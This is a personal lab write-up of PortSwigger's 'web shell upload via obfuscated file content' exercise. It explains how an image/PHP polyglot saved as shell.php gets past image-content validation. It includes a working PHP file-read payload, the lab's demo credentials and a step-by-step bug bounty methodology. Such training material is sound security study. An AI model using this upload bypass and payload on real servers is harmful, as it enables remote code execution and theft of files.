## Lab

**PortSwigger Web Security Academy — File Upload**

**Lab:** Web shell upload via obfuscated file content

**Credentials:**

```text
Username: wiener
Password: peter
```

---

# 1. Objective

The application contains a vulnerable image upload function.

The application performs **content validation** to verify that uploaded files are genuine images.

However, this validation can be bypassed by combining a valid image with PHP code.

The goal is to:

1. Login as `wiener`.
    
2. Create a file that contains valid image data.
    
3. Append PHP code to the image.
    
4. Upload the file using a `.php` extension.
    
5. Access the uploaded file.
    
6. Execute the PHP code.
    
7. Read:
    

```text
/home/carlos/secret
```

8. Submit the returned secret.
    

---

# 2. Initial Observation

After logging in with:

```text
wiener:peter
```

I found an image/avatar upload functionality.

The application checks the **actual contents** of the uploaded file to verify that it is a genuine image.

This means simply changing:

```text
shell.php
```

or changing the MIME type is not enough.

The server actually inspects the file content.

---

# 3. Creating the Payload

Instead of uploading a normal PHP file, I used a **valid image file** as the base.

Conceptually:

```text
Valid Image Content
+
PHP Code
=
Image + PHP Polyglot
```

The file retained valid image data so that it passed the application's image validation.

At the end of the image file, I added PHP code:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

---

# 4. Filename

The final filename was:

```text
shell.php
```

This is important because the server needs to recognize the file as PHP when it is requested.

The file therefore contained:

```text
[VALID IMAGE DATA]
[PHP CODE]
```

with:

```text
shell.php
```

as the filename.

---

# 5. Upload

I uploaded the modified file through the image upload functionality.

The application returned:

```text
Success
```

This demonstrated that the image validation accepted the file even though it contained additional PHP code.

---

# 6. Why the Validation Was Bypassed

The application verifies that the beginning/structure of the file is a valid image.

However, the PHP interpreter can still process PHP code embedded later in the file.

Conceptually:

```text
Image Validator
       ↓
Sees valid image
       ↓
Accepts file
```

while:

```text
PHP Interpreter
       ↓
Finds PHP code
       ↓
Executes PHP
```

Therefore, two different components interpret the same file differently.

---

# 7. Accessing the Uploaded File

After the upload, I accessed the generated file URL.

Because the filename ended with:

```text
.php
```

the server treated the uploaded file as PHP.

The PHP payload executed:

```php
file_get_contents('/home/carlos/secret')
```

and returned Carlos's secret.

I submitted the returned secret using the **Submit solution** button in the lab banner.

The lab was successfully solved.

---

# 8. Attack Chain

```text
Valid Image
     ↓
Append PHP Code
     ↓
Image + PHP
     ↓
Save as shell.php
     ↓
Image validation passes
     ↓
File stored on server
     ↓
Request shell.php
     ↓
PHP interpreter executes payload
     ↓
Read /home/carlos/secret
     ↓
Remote Code Execution
```

---

# 9. Core Concept — Polyglot File

The important concept in this lab is a **polyglot file**.

A polyglot is a file that can be interpreted as more than one type of content.

In this case:

```text
Image
+
PHP
```

The image validator sees:

```text
Valid Image
```

while the PHP interpreter sees:

```text
PHP Code
```

Therefore:

```text
Image Validation
        +
PHP Execution
        =
Server-Side Code Execution
```

---

# 10. Why This Is Different From MIME Bypass

In the previous Content-Type bypass lab, the application trusted:

```http
Content-Type: image/jpeg
```

Here, the application actually checks the **file contents**.

So simply changing:

```text
Content-Type
```

would not be enough.

The attack instead targets the relationship between:

```text
File Content Validation
        ↓
PHP Interpreter
```

---

# 11. Important Observation

The important behavior was:

```text
shell.php
+
valid image content
+
PHP code appended
        ↓
Upload successful
```

This proves that the image validator did not prevent additional executable content from being present in the file.

---

# 12. What to Check in Real Bug Bounty Testing

When an application performs content validation, investigate:

```text
File signature / magic bytes
Image parser
Filename
Extension
MIME type
Server-side processing
Storage location
Execution behavior
```

Do not assume:

```text
"Image validation exists"
```

means:

```text
"File upload is secure"
```

You need to understand what happens **after validation**.

---

# 13. Methodology

A useful workflow:

```text
Find Upload
    ↓
Upload genuine image
    ↓
Understand validation
    ↓
Use valid image as base
    ↓
Add controlled content
    ↓
Upload with executable extension
    ↓
Check storage location
    ↓
Request uploaded file
    ↓
Check whether server executes it
    ↓
Prove impact
```

---

# 14. Key Takeaways

### Content validation can still be bypassed

A validator may confirm:

```text
"Is this a valid image?"
```

without checking:

```text
"Does this file contain executable server-side code?"
```

---

### Extension still matters

The PHP code only becomes useful if the server processes the file as PHP.

Therefore:

```text
Valid Image
+
PHP Code
```

alone is not necessarily dangerous.

The complete chain requires:

```text
Valid Image
+
PHP Code
+
Executable PHP extension
+
Server-side PHP execution
```

---

### Always verify execution

Successful upload:

```text
200 OK
```

does not prove RCE.

The important verification is:

```text
Request uploaded file
        ↓
PHP executes
        ↓
Controlled output appears
```

---

# 15. Lab Classification

```text
Category:
File Upload

Primary Technique:
Polyglot File

Validation:
Image Content Validation

Payload:
Image + PHP

Impact:
Remote Code Execution

Key Concept:
Parser Differential / Polyglot File
```

---

# 16. Related Files

This lab belongs primarily to:

```text
File-Upload-Validation-Bypass.md
```

It should also be reviewed alongside:

```text
File-Upload-File-Execution.md
File-Upload-Advanced-Techniques.md
```

because it combines:

```text
Content Validation Bypass
        +
Polyglot File
        +
PHP Execution
```

---

# 17. One-Line Summary

> **A valid image was combined with PHP code and uploaded as `shell.php`; the image-content validation accepted the file while the PHP interpreter executed the appended code, resulting in Remote Code Execution.**